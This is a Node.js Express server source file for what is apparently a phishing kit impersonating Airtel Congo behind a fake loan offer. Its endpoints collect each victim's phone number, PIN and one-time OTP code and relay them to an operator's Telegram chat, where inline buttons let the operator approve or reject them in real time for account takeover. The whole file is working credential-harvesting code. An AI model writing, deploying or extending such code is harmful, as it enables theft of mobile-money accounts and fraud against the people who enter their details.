const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;
const applications = new Map();

app.use(express.static(__dirname));
app.use(express.json());

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/health", (req, res) => {
  res.status(200).json({ ok: true });
});

function calcLoan(principal, months) {
  const r = 0.15 / 12;
  const f = Math.pow(1 + r, months);
  const monthlyInstallment = Math.round(((principal * r * f) / (f - 1)) * 100) / 100;
  const totalRepayment = Math.round(monthlyInstallment * months * 100) / 100;
  const interest = Math.max(0, Math.round((totalRepayment - principal) * 100) / 100);
  return { monthlyInstallment, totalRepayment, interest };
}

function formatTelegramTime(dateObj = new Date()) {
  const m = String(dateObj.getMonth() + 1);
  const d = String(dateObj.getDate());
  const y = String(dateObj.getFullYear());
  const timeStr = dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
  return `${m}/${d}/${y}, ${timeStr}`;
}

function formatShortTime(dateObj = new Date()) {
  return dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
}

async function tg(method, body) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token || typeof fetch !== "function") return null;
  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    return await res.json();
  } catch (_) {
    return null;
  }
}

async function notifyAdmin(text, keyboard) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;
  return await tg("sendMessage", {
    chat_id: chatId,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

async function removeButtons(cb, updatedText) {
  if (!cb || !cb.message) return;
  await tg("editMessageText", {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text: updatedText,
    reply_markup: { inline_keyboard: [] }
  });
}

function buildLoginAttemptMessage(rec) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "📱 AIRTEL CONGO - LOGIN ATTEMPT",
    "",
    "🆕 NEW USER",
    `🇨🇬 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔢 PIN: ${rec.pinCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ User waiting for approval",
    "⏳ Timeout: 5 minutes"
  ].join("\n");
}

function buildLoginApprovedMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "✅ ALLOWED TO PROCEED",
    "",
    "🆕 NEW USER",
    `🇨🇬 ${rec.countyName}`,
    `📱 ${rec.phoneNumber}`,
    `🔐 ${rec.pinCode}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "✅ Status: Allowed to proceed",
    "➡️ Next: One-Time 6-Digit OTP",
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildLoginRejectedMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "❌ INVALID CREDENTIALS",
    "",
    "🆕 NEW USER",
    `🇨🇬 ${rec.countyName}`,
    `📱 ${rec.phoneNumber}`,
    `🔐 ${rec.pinCode}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "🚫 Status: Invalid credentials",
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildOneTimeOtpMessage(rec, otpCode) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "1️⃣ AIRTEL CONGO - ONE-TIME OTP",
    "",
    "🆕 NEW USER - ONE-TIME VERIFICATION",
    `🇨🇬 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔐 One-Time OTP Code: ${otpCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ Verify One-Time OTP:",
    "⏳ Timeout: 5 minutes",
    "📝 Final decision will be applied after approval"
  ].join("\n");
}

const loginAttemptKeyboard = (refId) => [
  [
    { text: "✅ Allow to proceed", callback_data: `approve:${refId}` },
    { text: "❌ Invalid credentials", callback_data: `reject_login:${refId}` }
  ]
];

const oneTimeOtpKeyboard = (refId) => [
  [
    { text: "✅ Correct", callback_data: `otp_approve:${refId}` },
    { text: "❌ Wrong Code", callback_data: `otp_wrong:${refId}` }
  ]
];

let lastUpdateId = 0;
async function pollTelegram() {
  if (!process.env.TELEGRAM_BOT_TOKEN) return;
  try {
    const data = await tg("getUpdates", {
      offset: lastUpdateId + 1,
      timeout: 10,
      allowed_updates: ["callback_query"]
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;
        const [action, refId] = cb.data.split(":");
        const rec = applications.get(refId);
        if (!rec) continue;

        if (action === "approve") rec.status = "OTP_REQUIRED";
        else if (action === "reject_login") rec.status = "REJECTED";
        else if (action === "otp_approve") rec.status = "COMPLETED";
        else if (action === "otp_wrong") rec.status = "OTP_WRONG";

        await tg("answerCallbackQuery", { callback_query_id: cb.id, text: "Updated" });

        if (cb.message && action === "approve") {
          await removeButtons(cb, buildLoginApprovedMessage(rec));
        } else if (cb.message && action === "reject_login") {
          await removeButtons(cb, buildLoginRejectedMessage(rec));
        } else if (cb.message && action === "otp_approve") {
          await removeButtons(cb, `${cb.message.text}\n\n✅ Correct / Approved`);
        } else if (cb.message && action === "otp_wrong") {
          await removeButtons(cb, `${cb.message.text}\n\n❌ Wrong Code -> Waiting for new OTP`);
        }
      }
    }
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.post("/api/submit-pin", async (req, res) => {
  const b = req.body || {};
  const principal = Number(b.principal);
  const months = Number(b.months);
  if (Number.isNaN(principal) || principal < 500 || principal > 500000) {
    return res.status(400).json({ ok: false, error: "Montant de pret invalide." });
  }
  const calc = calcLoan(principal, months || 6);
  const referenceId = `ACG-${Date.now()}`;
  const rec = {
    referenceId,
    countyName: String(b.countyName || "Congo"),
    countyCode: String(b.countyCode || "+242"),
    phoneNumber: String(b.phoneNumber || ""),
    pinCode: String(b.pinCode || ""),
    principal,
    months: months || 6,
    ...calc,
    status: "PENDING_ADMIN"
  };
  applications.set(referenceId, rec);

  await notifyAdmin(buildLoginAttemptMessage(rec), loginAttemptKeyboard(referenceId));

  return res.status(201).json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devApproveUrl: `/api/admin/action/approve/${referenceId}`,
    devRejectUrl: `/api/admin/action/reject_login/${referenceId}`,
    devOtpCode: "123456"
  });
});

app.get("/api/status/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Introuvable" });
  return res.json({ ok: true, referenceId: rec.referenceId, status: rec.status });
});

app.get("/api/admin/action/:action/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).send("Introuvable");
  const map = {
    approve: "OTP_REQUIRED",
    reject_login: "REJECTED",
    otp_approve: "COMPLETED",
    otp_wrong: "OTP_WRONG"
  };
  if (map[req.params.action]) rec.status = map[req.params.action];
  return res.send(`Status: ${rec.status}`);
});

app.post("/api/verify-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expiree" });
  if (!/^\d{6}$/.test(String(otp || "").trim())) {
    return res.status(400).json({ ok: false, error: "Entrez un code OTP unique a 6 chiffres." });
  }
  rec.otp6 = String(otp).trim();
  rec.status = "OTP_PENDING_ADMIN";
  await notifyAdmin(buildOneTimeOtpMessage(rec, rec.otp6), oneTimeOtpKeyboard(referenceId));
  return res.json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devOtpApproveUrl: `/api/admin/action/otp_approve/${referenceId}`,
    devOtpWrongUrl: `/api/admin/action/otp_wrong/${referenceId}`
  });
});

app.listen(PORT, () => {
  console.log(`Server running on ${PORT}`);
  pollTelegram();
});
  
